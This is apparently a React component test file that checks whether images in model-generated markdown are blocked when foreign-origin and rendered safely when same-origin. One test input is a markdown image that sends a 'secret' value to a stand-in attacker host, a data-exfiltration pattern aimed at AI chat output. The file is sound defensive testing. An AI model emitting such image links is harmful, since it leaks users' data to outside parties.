import { render } from '@testing-library/react';
import { describe, expect, it } from 'vitest';

import { MarkdownContent } from '../components/MarkdownContent';

describe('markdown images in model text', () => {
  it('renders a foreign-origin image as its alt text, without an <img>', () => {
    const { container, getByText } = render(
      <MarkdownContent content="![Diagramm](https://attacker.tld/?d=secret)" />
    );
    expect(container.querySelector('img')).toBeNull();
    expect(container.innerHTML).not.toContain('attacker.tld');
    expect(getByText('Diagramm')).toBeTruthy();
  });

  it('blocks a protocol-relative image', () => {
    const { container } = render(<MarkdownContent content="![x](//attacker.tld/a.png)" />);
    expect(container.querySelector('img')).toBeNull();
  });

  it('renders a same-origin image with referrerPolicy no-referrer', () => {
    const src = `${window.location.origin}/api/share/abc/preview`;
    const { container } = render(<MarkdownContent content={`![Vorschau](${src})`} />);
    const img = container.querySelector('img');
    expect(img).not.toBeNull();
    expect(img?.getAttribute('src')).toBe(src);
    expect(img?.getAttribute('referrerpolicy')).toBe('no-referrer');
    expect(img?.getAttribute('loading')).toBe('lazy');
  });

  it('renders a root-relative image', () => {
    const { container } = render(<MarkdownContent content="![x](/api/share/abc/preview)" />);
    expect(container.querySelector('img')?.getAttribute('src')).toBe('/api/share/abc/preview');
  });
});
